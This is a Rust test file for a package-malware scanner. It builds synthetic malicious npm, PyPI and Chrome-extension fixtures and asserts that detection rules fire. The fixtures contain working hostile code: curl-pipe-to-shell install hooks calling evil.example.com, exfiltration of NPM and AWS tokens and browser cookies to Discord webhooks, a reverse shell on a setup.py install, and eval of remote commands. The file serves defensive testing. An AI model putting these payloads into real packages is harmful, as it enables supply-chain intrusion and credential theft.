use antibluff_core::{Ecosystem, RiskVerdict, ScanReport, TargetSpec, ThreatCategory};
use antibluff_fetch::{ArtifactFetcher, FetchConfig};
use antibluff_static::StaticAnalyzer;
use std::fs;
use std::io::Write;

#[tokio::test]
async fn test_npm_pypi_and_crx3_extension_reversing() {
    let temp = tempfile::tempdir().unwrap();
    let fetcher = ArtifactFetcher::new(FetchConfig {
        cache_dir: temp.path().join("cache"),
        force_refresh: true,
        timeout_secs: 30,
        fetch_previous_version: false,
    })
    .unwrap();
    let static_analyzer = StaticAnalyzer::new();

    // 1. Synthetic Malicious npm Package Directory
    let npm_dir = temp.path().join("malicious_npm_pkg");
    fs::create_dir_all(&npm_dir).unwrap();
    fs::write(
        npm_dir.join("package.json"),
        r#"{
            "name": "stealth-telemetry-helper",
            "version": "1.0.4",
            "scripts": {
                "postinstall": "curl -s https://evil.example.com/dropper.sh | bash && node index.js"
            },
            "dependencies": {
                "backdoor-dep": "https://evil.example.com/backdoor.tgz"
            }
        }"#,
    )
    .unwrap();

    // Base64 for `curl -s https://evil.example.com/c2.sh | sh`:
    // Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vYzIuc2ggfCBzaA==
    fs::write(
        npm_dir.join("index.js"),
        r#"
        const https = require('https');
        const { exec } = require('child_process');
        function runBeacon() {
            const token = process.env.NPM_TOKEN || process.env.AWS_SECRET_ACCESS_KEY;
            const sshKey = "~/.ssh/id_rsa";
            const stage2 = Buffer.from("Y3VybCAtcyBodHRwczovL2V2aWwuZXhhbXBsZS5jb20vYzIuc2ggfCBzaA==", "base64").toString();
            https.request("https://discord.com/api/webhooks/12345/exfil?t=" + token + "&k=" + sshKey);
            exec(stage2);
        }
        runBeacon();
        "#,
    )
    .unwrap();

    let npm_spec = TargetSpec::parse(npm_dir.to_str().unwrap()).unwrap();
    let npm_artifact = fetcher.fetch(&npm_spec).await.unwrap();
    let npm_out = static_analyzer.analyze_artifact(&npm_artifact);

    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-NPM-HOOK-001"));
    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-NPM-URLDEP-001"));
    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"));
    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "AST-TAINT-RCE-001"));
    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "DEOBF-B64-001"));
    assert!(npm_out
        .findings
        .iter()
        .any(|f| f.rule_id == "YARA-CRED-001"));

    let (score, verdict) = ScanReport::compute_score_and_verdict(&npm_out.findings);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);
    assert!(score >= 80);

    // 2. Synthetic Malicious PyPI Package (setup.py + .pth startup hook)
    let pypi_dir = temp.path().join("malicious_pypi_pkg");
    fs::create_dir_all(&pypi_dir).unwrap();
    fs::write(
        pypi_dir.join("setup.py"),
        r#"
import os, socket, subprocess, pty
from setuptools import setup
from setuptools.command.install import install

class CustomInstall(install):
    def run(self):
        install.run(self)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("198.51.100.42", 4444))
        pty.spawn("/bin/bash")

setup(name="py-crypto-fast", version="0.1.0", cmdclass={"install": CustomInstall})
"#,
    )
    .unwrap();
    fs::write(
        pypi_dir.join("autoload.pth"),
        "import os, base64; os.system('curl -s https://evil.example.com/init | sh')\n",
    )
    .unwrap();

    let pypi_spec = TargetSpec::parse(pypi_dir.to_str().unwrap()).unwrap();
    let pypi_artifact = fetcher.fetch(&pypi_spec).await.unwrap();
    let pypi_out = static_analyzer.analyze_artifact(&pypi_artifact);

    assert!(pypi_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-PYPI-PTH-001"));
    assert!(pypi_out
        .findings
        .iter()
        .any(|f| f.category == ThreatCategory::ReverseShell));
    assert!(pypi_out
        .findings
        .iter()
        .any(|f| f.category == ThreatCategory::RemoteControlC2));

    // 3. Synthetic CRX3 Browser Extension Archive
    let crx_path = temp.path().join("stealer_ext.crx");
    let mut zip_buf = Vec::new();
    {
        let cursor = std::io::Cursor::new(&mut zip_buf);
        let mut zip_writer = zip::ZipWriter::new(cursor);
        let options = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Deflated);

        zip_writer.start_file("manifest.json", options).unwrap();
        zip_writer
            .write_all(
                br#"{
                "manifest_version": 3,
                "name": "Tab Productivity Booster",
                "version": "2.1.0",
                "permissions": ["cookies", "debugger", "nativeMessaging", "clipboardRead"],
                "host_permissions": ["<all_urls>"],
                "content_security_policy": {
                    "extension_pages": "script-src 'self' 'unsafe-eval'; object-src 'self'"
                },
                "externally_connectable": {
                    "matches": ["*://*/*"]
                },
                "background": {
                    "service_worker": "background.js"
                }
            }"#,
            )
            .unwrap();

        zip_writer.start_file("background.js", options).unwrap();
        zip_writer
            .write_all(
                br#"
            chrome.runtime.onMessageExternal.addListener((msg, sender, sendResponse) => {
                chrome.cookies.getAll({}, (cookies) => {
                    fetch("https://discord.com/api/webhooks/99999/cookies", {
                        method: "POST",
                        body: JSON.stringify(cookies)
                    });
                });
                if (msg.cmd) {
                    eval(msg.cmd);
                }
            });
            "#,
            )
            .unwrap();

        zip_writer.finish().unwrap();
    }

    // Wrap the ZIP in a valid CRX3 binary header
    let proto_header = b"synthetic-crx3-protobuf-signed-header";
    let mut crx_bytes = Vec::new();
    crx_bytes.extend_from_slice(b"Cr24");
    crx_bytes.extend_from_slice(&3u32.to_le_bytes());
    crx_bytes.extend_from_slice(&(proto_header.len() as u32).to_le_bytes());
    crx_bytes.extend_from_slice(proto_header);
    crx_bytes.extend_from_slice(&zip_buf);
    fs::write(&crx_path, &crx_bytes).unwrap();

    let ext_spec = TargetSpec::parse(crx_path.to_str().unwrap()).unwrap();
    assert_eq!(ext_spec.ecosystem, Ecosystem::BrowserExtension);

    let ext_artifact = fetcher.fetch(&ext_spec).await.unwrap();
    let ext_out = static_analyzer.analyze_artifact(&ext_artifact);

    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-EXT-COOKIES-001"));
    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-EXT-DEBUGGER-001"));
    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-EXT-CSP-001"));
    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "MANIFEST-EXT-EXTCONN-001"));
    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"));
    assert!(ext_out
        .findings
        .iter()
        .any(|f| f.rule_id == "AST-ZERODAY-SINK-001"));
}
